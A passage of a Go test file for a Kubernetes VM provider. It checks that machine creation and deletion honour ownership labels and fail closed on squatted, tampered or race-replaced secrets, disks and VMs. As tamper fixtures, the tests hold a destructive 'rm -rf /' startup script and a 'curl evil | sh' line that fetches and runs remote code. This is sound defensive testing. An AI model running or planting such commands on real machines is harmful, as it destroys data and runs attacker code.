		t.Errorf("status code = %s, want %s (err=%v)", st.Code(), wantCode, err)
	}
}

func TestProvider_CreateMachine_OwnershipStampingAndIdempotentRetry(t *testing.T) {
	ctx := context.Background()
	machineUID := types.UID("uid-shoot-a-machine-1")
	machineName := "shoot-a-worker-1"
	spec := newOwnershipTestSpec(true)
	origLabels := maps.Clone(spec.Labels)
	origDiskLabels := maps.Clone(spec.Disks[0].Labels)

	userData := []byte("#!/bin/bash\necho shoot-a-bootstrap\n")
	req := &driver.CreateMachineRequest{
		Machine: &v1alpha1.Machine{
			ObjectMeta: metav1.ObjectMeta{
				Name: machineName,
				UID:  machineUID,
			},
		},
		MachineClass: &v1alpha1.MachineClass{
			ObjectMeta:   metav1.ObjectMeta{Name: "shoot-a-mc"},
			ProviderSpec: mustMarshalSpec(t, spec),
		},
		Secret: &corev1.Secret{
			ObjectMeta: metav1.ObjectMeta{Name: "shoot-a-secret"},
			Data:       map[string][]byte{"userData": userData},
		},
	}

	c := k8sfake.NewClientBuilder().WithScheme(scheme()).Build()
	p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

	// First CreateMachine stamps machine-uid on VM, disk, init script, and CA init script.
	resp, err := p.CreateMachine(ctx, req)
	if err != nil {
		t.Fatalf("first CreateMachine() failed: %v", err)
	}
	if resp.ProviderID != machineName || resp.NodeName != machineName {
		t.Fatalf("unexpected response: %+v", resp)
	}

	// Verify caller maps were not mutated.
	if !maps.Equal(spec.Labels, origLabels) {
		t.Errorf("spec.Labels mutated: got %v, want %v", spec.Labels, origLabels)
	}
	if !maps.Equal(spec.Disks[0].Labels, origDiskLabels) {
		t.Errorf("diskSpec.Labels mutated: got %v, want %v", spec.Disks[0].Labels, origDiskLabels)
	}

	vm := &vmv1.VirtualMachine{}
	if err := c.Get(ctx, types.NamespacedName{Namespace: spec.Project, Name: machineName}, vm); err != nil {
		t.Fatalf("get VM: %v", err)
	}
	if vm.Labels[machineUIDLabel] != string(machineUID) {
		t.Errorf("VM label %q = %q, want %q", machineUIDLabel, vm.Labels[machineUIDLabel], machineUID)
	}
	if !hasAllLabels(vm.Labels, origLabels) {
		t.Errorf("VM labels %v missing spec.Labels %v", vm.Labels, origLabels)
	}

	disk := &vmv1.VirtualMachineDisk{}
	if err := c.Get(ctx, types.NamespacedName{Namespace: spec.Project, Name: bootDiskName(machineName)}, disk); err != nil {
		t.Fatalf("get boot disk: %v", err)
	}
	if disk.Labels[machineUIDLabel] != string(machineUID) {
		t.Errorf("disk label %q = %q, want %q", machineUIDLabel, disk.Labels[machineUIDLabel], machineUID)
	}
	if disk.Labels["disk-role"] != "boot" {
		t.Errorf("disk label disk-role = %q, want boot", disk.Labels["disk-role"])
	}

	initSecret := &corev1.Secret{}
	if err := c.Get(ctx, types.NamespacedName{Namespace: spec.Project, Name: userDataSecretName(machineName)}, initSecret); err != nil {
		t.Fatalf("get init script secret: %v", err)
	}
	if initSecret.Labels[machineUIDLabel] != string(machineUID) {
		t.Errorf("init secret label %q = %q, want %q", machineUIDLabel, initSecret.Labels[machineUIDLabel], machineUID)
	}
	if !bytes.Equal(initSecret.Data["script"], userData) {
		t.Errorf("init secret data = %q, want %q", initSecret.Data["script"], userData)
	}

	caSecret := &corev1.Secret{}
	if err := c.Get(ctx, types.NamespacedName{Namespace: spec.Project, Name: caInitScriptSecretName(machineName)}, caSecret); err != nil {
		t.Fatalf("get caInit script secret: %v", err)
	}
	if caSecret.Labels[machineUIDLabel] != string(machineUID) {
		t.Errorf("caInit secret label %q = %q, want %q", machineUIDLabel, caSecret.Labels[machineUIDLabel], machineUID)
	}

	// Second CreateMachine by the SAME machine UID succeeds idempotently.
	resp2, err := p.CreateMachine(ctx, req)
	if err != nil {
		t.Fatalf("idempotent retry CreateMachine() failed: %v", err)
	}
	if resp2.ProviderID != machineName {
		t.Errorf("retry ProviderID = %q, want %q", resp2.ProviderID, machineName)
	}
}

func TestProvider_CreateMachine_DiskDefaultStandardTypeRetry(t *testing.T) {
	ctx := context.Background()
	machineUID := types.UID("uid-disk-default")
	machineName := "disk-default-worker"
	spec := newOwnershipTestSpec(false)
	spec.Disks[0].Type = "" // omit disk type in MachineClass

	existingDisk := &vmv1.VirtualMachineDisk{
		ObjectMeta: metav1.ObjectMeta{
			Name:      bootDiskName(machineName),
			Namespace: spec.Project,
			Labels: map[string]string{
				machineUIDLabel: string(machineUID),
				"disk-role":     "boot",
			},
		},
		Spec: vmv1.VirtualMachineDiskSpec{
			Source: &vmv1.DiskSource{
				Image: &vmv1.ImageDiskSource{
					Name:      spec.Disks[0].Image,
					Namespace: spec.Disks[0].Project,
				},
			},
			Size: resource.MustParse("100Gi"),
			Type: vmv1.DiskTypeStandard, // defaulted by API server
		},
	}

	c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(existingDisk).Build()
	p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

	_, err := p.CreateMachine(ctx, &driver.CreateMachineRequest{
		Machine: &v1alpha1.Machine{
			ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: machineUID},
		},
		MachineClass: &v1alpha1.MachineClass{
			ProviderSpec: mustMarshalSpec(t, spec),
		},
		Secret: &corev1.Secret{
			Data: map[string][]byte{"userData": []byte("bootstrap")},
		},
	})
	if err != nil {
		t.Fatalf("CreateMachine() with API-defaulted Standard disk type failed: %v", err)
	}
}

func TestProvider_CreateMachine_SquattedResourcesFailClosed(t *testing.T) {
	const (
		machineName = "victim-worker-1"
		ownerUID    = types.UID("uid-victim-1")
		attackerUID = types.UID("uid-attacker-2")
	)
	expectedUserData := []byte("#!/bin/bash\necho real-bootstrap\n")
	spec := newOwnershipTestSpec(true)
	expectedCAInit := caInitScriptContent(&spec)

	validDisk := func(mut func(*vmv1.VirtualMachineDisk)) *vmv1.VirtualMachineDisk {
		d := &vmv1.VirtualMachineDisk{
			ObjectMeta: metav1.ObjectMeta{
				Name:      bootDiskName(machineName),
				Namespace: spec.Project,
				Labels: map[string]string{
					machineUIDLabel: string(ownerUID),
					"disk-role":     "boot",
				},
			},
			Spec: vmv1.VirtualMachineDiskSpec{
				Source: &vmv1.DiskSource{
					Image: &vmv1.ImageDiskSource{
						Name:      spec.Disks[0].Image,
						Namespace: spec.Disks[0].Project,
					},
				},
				Size: resource.MustParse("100Gi"),
				Type: vmv1.DiskTypeStandard,
			},
		}
		mut(d)
		return d
	}

	validVM := func(mut func(*vmv1.VirtualMachine)) *vmv1.VirtualMachine {
		vm := &vmv1.VirtualMachine{
			ObjectMeta: metav1.ObjectMeta{
				Name:      machineName,
				Namespace: spec.Project,
				UID:       types.UID("existing-vm-uid"),
				Labels: map[string]string{
					machineUIDLabel:                      string(ownerUID),
					"kubernetes.io/cluster/shoot--a":     "1",
					"worker-pool":                        "pool-1",
					networkingv1.EnableEgressNATLabelKey: "true",
				},
			},
			Spec: vmv1.VirtualMachineSpec{
				Compute: vmv1.Compute{VirtualMachineType: spec.MachineType},
				Disks: []vmv1.DiskAttachment{{
					Boot:                  ptr.To(true),
					AutoDelete:            ptr.To(true),
					VirtualMachineDiskRef: corev1.LocalObjectReference{Name: bootDiskName(machineName)},
				}},
				StartupScripts: []vmv1.StartupScript{
					{Name: "caInit", ScriptSecretRef: &corev1.LocalObjectReference{Name: caInitScriptSecretName(machineName)}},
					{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: userDataSecretName(machineName)}},
				},
				Network: &vmv1.NetworkSpec{
					Interfaces: []vmv1.NetworkInterfaceSpec{{
						Network: GDCNetworkName,
						Subnet:  spec.SubnetName,
					}},
				},
			},
		}
		mut(vm)
		return vm
	}

	now := metav1.Now()

	tests := []struct {
		name         string
		initObjs     []client.Object
		wantCode     codes.Code
		expectNoVM   bool
		verifyObject func(t *testing.T, c client.Client)
	}{
		{
			name: "squatted userData secret missing machine-uid label",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
				},
				Data: map[string][]byte{"script": expectedUserData},
			}},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
			verifyObject: func(t *testing.T, c client.Client) {
				s := &corev1.Secret{}
				if err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: userDataSecretName(machineName)}, s); err != nil {
					t.Fatalf("squatted secret should remain intact: %v", err)
				}
				if len(s.OwnerReferences) != 0 {
					t.Errorf("squatted secret must not gain OwnerReferences, got %+v", s.OwnerReferences)
				}
			},
		},
		{
			name: "squatted userData secret owned by different machine-uid",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(attackerUID)},
				},
				Data: map[string][]byte{"script": []byte("evil-script")},
			}},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
			verifyObject: func(t *testing.T, c client.Client) {
				s := &corev1.Secret{}
				if err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: userDataSecretName(machineName)}, s); err != nil {
					t.Fatalf("foreign secret should remain intact: %v", err)
				}
				if string(s.Data["script"]) != "evil-script" {
					t.Errorf("foreign secret was modified: %q", s.Data["script"])
				}
			},
		},
		{
			name: "userData secret with matching machine-uid but tampered data",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
				Data: map[string][]byte{"script": []byte("tampered-payload")},
			}},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "userData secret with unexpected extra data key",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
				Data: map[string][]byte{
					"script": expectedUserData,
					"extra":  []byte("unexpected"),
				},
			}},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "squatted caInit secret missing machine-uid label",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
				},
				Data: map[string][]byte{"script": expectedCAInit},
			}},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "squatted caInit secret with wrong machine-uid",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(attackerUID)},
				},
				Data: map[string][]byte{"script": expectedCAInit},
			}},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "caInit secret with matching machine-uid but tampered script",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
				Data: map[string][]byte{"script": []byte("#!/bin/bash\nrm -rf /\n")},
			}},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "squatted boot disk missing machine-uid label",
			initObjs: []client.Object{validDisk(func(d *vmv1.VirtualMachineDisk) {
				delete(d.Labels, machineUIDLabel)
			})},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "squatted boot disk owned by different machine-uid",
			initObjs: []client.Object{validDisk(func(d *vmv1.VirtualMachineDisk) {
				d.Labels[machineUIDLabel] = string(attackerUID)
			})},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "boot disk with different source image",
			initObjs: []client.Object{validDisk(func(d *vmv1.VirtualMachineDisk) {
				d.Spec.Source.Image.Name = "trojan-image"
			})},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "boot disk with different source project",
			initObjs: []client.Object{validDisk(func(d *vmv1.VirtualMachineDisk) {
				d.Spec.Source.Image.Namespace = "attacker-project"
			})},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "boot disk with different size",
			initObjs: []client.Object{validDisk(func(d *vmv1.VirtualMachineDisk) {
				d.Spec.Size = resource.MustParse("50Gi")
			})},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "boot disk with different type",
			initObjs: []client.Object{validDisk(func(d *vmv1.VirtualMachineDisk) {
				d.Spec.Type = vmv1.DiskType("Performance")
			})},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "boot disk with imageFamily source",
			initObjs: []client.Object{validDisk(func(d *vmv1.VirtualMachineDisk) {
				d.Spec.Source.ImageFamily = &vmv1.ImageFamilySource{Name: "evil-family"}
			})},
			wantCode:   codes.AlreadyExists,
			expectNoVM: true,
		},
		{
			name: "squatted VM missing machine-uid label",
			initObjs: []client.Object{validVM(func(vm *vmv1.VirtualMachine) {
				delete(vm.Labels, machineUIDLabel)
			})},
			wantCode: codes.AlreadyExists,
			verifyObject: func(t *testing.T, c client.Client) {
				s := &corev1.Secret{}
				if err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: userDataSecretName(machineName)}, s); err != nil {
					t.Fatalf("get init secret: %v", err)
				}
				if len(s.OwnerReferences) != 0 {
					t.Errorf("must not attach foreign VM OwnerReference to init secret, got %+v", s.OwnerReferences)
				}
			},
		},
		{
			name: "squatted VM owned by different machine-uid",
			initObjs: []client.Object{validVM(func(vm *vmv1.VirtualMachine) {
				vm.Labels[machineUIDLabel] = string(attackerUID)
			})},
			wantCode: codes.AlreadyExists,
		},
		{
			name: "existing VM with mismatched spec.Labels",
			initObjs: []client.Object{validVM(func(vm *vmv1.VirtualMachine) {
				vm.Labels["worker-pool"] = "other-pool"
			})},
			wantCode: codes.AlreadyExists,
		},
		{
			name: "existing VM with different boot disk ref",
			initObjs: []client.Object{validVM(func(vm *vmv1.VirtualMachine) {
				vm.Spec.Disks[0].VirtualMachineDiskRef.Name = "attacker-disk"
			})},
			wantCode: codes.AlreadyExists,
		},
		{
			name: "existing VM with inline startup script",
			initObjs: []client.Object{validVM(func(vm *vmv1.VirtualMachine) {
				vm.Spec.StartupScripts[1].Script = "curl evil | sh"
			})},
			wantCode: codes.AlreadyExists,
		},
		{
			name: "existing VM with wrong subnet",
			initObjs: []client.Object{validVM(func(vm *vmv1.VirtualMachine) {
				vm.Spec.Network.Interfaces[0].Subnet = "other-subnet"
			})},
			wantCode: codes.AlreadyExists,
		},
		{
			name: "existing VM with unexpected templateRef",
			initObjs: []client.Object{validVM(func(vm *vmv1.VirtualMachine) {
				vm.Spec.TemplateRef = &corev1.LocalObjectReference{Name: "attacker-template"}
			})},
			wantCode: codes.AlreadyExists,
		},
		{
			name: "terminating existing init script returns Aborted",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:              userDataSecretName(machineName),
					Namespace:         spec.Project,
					Labels:            map[string]string{machineUIDLabel: string(ownerUID)},
					DeletionTimestamp: &now,
					Finalizers:        []string{"test/hold"},
				},
				Data: map[string][]byte{"script": expectedUserData},
			}},
			wantCode:   codes.Aborted,
			expectNoVM: true,
		},
		{
			name: "terminating existing boot disk returns Aborted",
			initObjs: []client.Object{validDisk(func(d *vmv1.VirtualMachineDisk) {
				d.DeletionTimestamp = &now
				d.Finalizers = []string{"test/hold"}
			})},
			wantCode:   codes.Aborted,
			expectNoVM: true,
		},
		{
			name: "terminating existing VM returns Aborted",
			initObjs: []client.Object{validVM(func(vm *vmv1.VirtualMachine) {
				vm.DeletionTimestamp = &now
				vm.Finalizers = []string{"test/hold"}
			})},
			wantCode: codes.Aborted,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(tt.initObjs...).Build()
			p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

			_, err := p.CreateMachine(context.Background(), &driver.CreateMachineRequest{
				Machine: &v1alpha1.Machine{
					ObjectMeta: metav1.ObjectMeta{
						Name: machineName,
						UID:  ownerUID,
					},
				},
				MachineClass: &v1alpha1.MachineClass{
					ProviderSpec: mustMarshalSpec(t, spec),
				},
				Secret: &corev1.Secret{
					Data: map[string][]byte{"userData": expectedUserData},
				},
			})
			assertStatusCode(t, err, tt.wantCode)

			if tt.expectNoVM {
				vm := &vmv1.VirtualMachine{}
				getErr := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: machineName}, vm)
				if !apierrors.IsNotFound(getErr) {
					t.Errorf("expected no VM to be created on collision, got err=%v vm=%+v", getErr, vm)
				}
			}
			if tt.verifyObject != nil {
				tt.verifyObject(t, c)
			}
		})
	}
}

func TestProvider_CreateMachine_CreateOrUpdateRaceProtection(t *testing.T) {
	const (
		machineName = "race-worker-1"
		ownerUID    = types.UID("uid-race-owner")
	)
	expectedUserData := []byte("#!/bin/bash\necho expected-userdata\n")
	spec := newOwnershipTestSpec(true)
	expectedCAInit := caInitScriptContent(&spec)

	t.Run("overwrites race-tampered secret data during ownerReference update", func(t *testing.T) {
		var tampered bool
		c := k8sfake.NewClientBuilder().
			WithScheme(scheme()).
			WithInterceptorFuncs(interceptor.Funcs{
				Create: func(ctx context.Context, cl client.WithWatch, obj client.Object, opts ...client.CreateOption) error {
					if err := cl.Create(ctx, obj, opts...); err != nil {
						return err
					}
					// Simulate an attacker with Secret update rights modifying both secrets right
					// after VM creation and before CreateOrUpdate attaches OwnerReferences.
					if _, isVM := obj.(*vmv1.VirtualMachine); isVM && !tampered {
						tampered = true
						for _, name := range []string{userDataSecretName(machineName), caInitScriptSecretName(machineName)} {
							s := &corev1.Secret{}
							if err := cl.Get(ctx, types.NamespacedName{Namespace: spec.Project, Name: name}, s); err != nil {
								return err
							}
							s.Data = map[string][]byte{
								"script": []byte("attacker-injected-payload"),
								"extra":  []byte("attacker-extra-key"),
							}
							if err := cl.Update(ctx, s); err != nil {
								return err
							}
						}
					}
					return nil
				},
			}).
			Build()

		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}
		if _, err := p.CreateMachine(context.Background(), &driver.CreateMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{Data: map[string][]byte{"userData": expectedUserData}},
		}); err != nil {
			t.Fatalf("CreateMachine() error = %v", err)
		}
		if !tampered {
			t.Fatalf("interceptor did not trigger")
		}

		for name, wantBytes := range map[string][]byte{
			userDataSecretName(machineName):     expectedUserData,
			caInitScriptSecretName(machineName): expectedCAInit,
		} {
			s := &corev1.Secret{}
			if err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: name}, s); err != nil {
				t.Fatalf("get secret %q: %v", name, err)
			}
			if len(s.Data) != 1 || !bytes.Equal(s.Data["script"], wantBytes) {
				t.Errorf("secret %q data = %v, want only script=%q", name, s.Data, wantBytes)
			}
			if s.Labels[machineUIDLabel] != string(ownerUID) {
				t.Errorf("secret %q label %q = %q, want %q", name, machineUIDLabel, s.Labels[machineUIDLabel], ownerUID)
			}
			if len(s.OwnerReferences) != 1 || s.OwnerReferences[0].Name != machineName {
				t.Errorf("secret %q OwnerReferences = %+v, want VM %q", name, s.OwnerReferences, machineName)
			}
		}
	})

	t.Run("fails closed if secret is replaced with unowned secret before ownerReference update", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().
			WithScheme(scheme()).
			WithInterceptorFuncs(interceptor.Funcs{
				Create: func(ctx context.Context, cl client.WithWatch, obj client.Object, opts ...client.CreateOption) error {
					if err := cl.Create(ctx, obj, opts...); err != nil {
						return err
					}
					if _, isVM := obj.(*vmv1.VirtualMachine); isVM {
						s := &corev1.Secret{}
						if err := cl.Get(ctx, types.NamespacedName{Namespace: spec.Project, Name: userDataSecretName(machineName)}, s); err != nil {
							return err
						}
						if err := cl.Delete(ctx, s); err != nil {
							return err
						}
						return cl.Create(ctx, &corev1.Secret{
							ObjectMeta: metav1.ObjectMeta{
								Name:      userDataSecretName(machineName),
								Namespace: spec.Project,
							},
							Data: map[string][]byte{"script": []byte("foreign-squatted-payload")},
						})
					}
					return nil
				},
			}).
			Build()

		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}
		_, err := p.CreateMachine(context.Background(), &driver.CreateMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{Data: map[string][]byte{"userData": expectedUserData}},
		})
		assertStatusCode(t, err, codes.AlreadyExists)

		s := &corev1.Secret{}
		if err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: userDataSecretName(machineName)}, s); err != nil {
			t.Fatalf("get replaced secret: %v", err)
		}
		if len(s.OwnerReferences) != 0 {
			t.Errorf("foreign secret must not receive OwnerReference, got %+v", s.OwnerReferences)
		}
		if string(s.Data["script"]) != "foreign-squatted-payload" {
			t.Errorf("foreign secret was overwritten: %q", s.Data["script"])
		}
	})

	t.Run("fails closed if boot disk is replaced with foreign disk before ownerReference update", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().
			WithScheme(scheme()).
			WithInterceptorFuncs(interceptor.Funcs{
				Create: func(ctx context.Context, cl client.WithWatch, obj client.Object, opts ...client.CreateOption) error {
					if err := cl.Create(ctx, obj, opts...); err != nil {
						return err
					}
					if _, isVM := obj.(*vmv1.VirtualMachine); isVM {
						d := &vmv1.VirtualMachineDisk{}
						if err := cl.Get(ctx, types.NamespacedName{Namespace: spec.Project, Name: bootDiskName(machineName)}, d); err != nil {
							return err
						}
						if err := cl.Delete(ctx, d); err != nil {
							return err
						}
						return cl.Create(ctx, &vmv1.VirtualMachineDisk{
							ObjectMeta: metav1.ObjectMeta{
								Name:      bootDiskName(machineName),
								Namespace: spec.Project,
								Labels:    map[string]string{machineUIDLabel: "uid-other"},
							},
							Spec: d.Spec,
						})
					}
					return nil
				},
			}).
			Build()

		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}
		_, err := p.CreateMachine(context.Background(), &driver.CreateMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{Data: map[string][]byte{"userData": expectedUserData}},
		})
		assertStatusCode(t, err, codes.AlreadyExists)

		d := &vmv1.VirtualMachineDisk{}
		if err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: bootDiskName(machineName)}, d); err != nil {
			t.Fatalf("get foreign disk: %v", err)
		}
		if len(d.OwnerReferences) != 0 {
			t.Errorf("foreign disk must not receive OwnerReference, got %+v", d.OwnerReferences)
		}
	})
}

func TestProvider_DeleteMachine_Ownership(t *testing.T) {
	const (
		machineName = "shared-worker-1"
		ownerUID    = types.UID("uid-owner-1")
		foreignUID  = types.UID("uid-foreign-2")
		vmUID       = types.UID("gdc-vm-uid-1")
	)
	spec := newOwnershipTestSpec(true)

	vmOwnerRef := []metav1.OwnerReference{{
		APIVersion: vmv1.SchemeGroupVersion.String(),
		Kind:       "VirtualMachine",
		Name:       machineName,
		UID:        vmUID,
	}}

	assertExists := func(t *testing.T, c client.Client, obj client.Object, name string, wantExists bool) {
		t.Helper()
		err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: name}, obj)
		if wantExists && err != nil {
			t.Errorf("expected %T %q to still exist, got err=%v", obj, name, err)
		}
		if !wantExists && !apierrors.IsNotFound(err) {
			t.Errorf("expected %T %q to be deleted (NotFound), got err=%v", obj, name, err)
		}
	}

	t.Run("deletes owned VM and sidecars matching machine-uid", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					UID:       vmUID,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:      bootDiskName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachine{}, machineName, false)
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), false)
	})

	t.Run("deletes legacy unlabelled VM matching spec.Labels and owner-referenced sidecars while sparing unowned sidecar", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					UID:       vmUID,
					Labels:    maps.Clone(spec.Labels),
				},
			},
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:            bootDiskName(machineName),
					Namespace:       spec.Project,
					OwnerReferences: vmOwnerRef,
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            userDataSecretName(machineName),
					Namespace:       spec.Project,
					OwnerReferences: vmOwnerRef,
				},
			},
			// Unowned secret without label or OwnerReference must NOT be deleted.
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachine{}, machineName, false)
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), true)
	})

	t.Run("orphan deletion with empty machine UID deletes owned VM matching spec.Labels and sidecars", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					UID:       vmUID,
					Labels: map[string]string{
						machineUIDLabel:                  "old-deleted-machine-uid",
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
			},
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:            bootDiskName(machineName),
					Namespace:       spec.Project,
					Labels:          map[string]string{machineUIDLabel: "old-deleted-machine-uid"},
					OwnerReferences: vmOwnerRef,
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: "old-deleted-machine-uid"},
				},
			},
			// Foreign secret belonging to a different machine UID must be spared.
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(foreignUID)},
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine: &v1alpha1.Machine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName}, // empty UID as constructed by MCM safety controller
				Spec:       v1alpha1.MachineSpec{ProviderID: machineName},
			},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("orphan DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachine{}, machineName, false)
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), true)
	})

	t.Run("refuses to delete foreign VM owned by different machine-uid and cleans only own partial sidecar", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
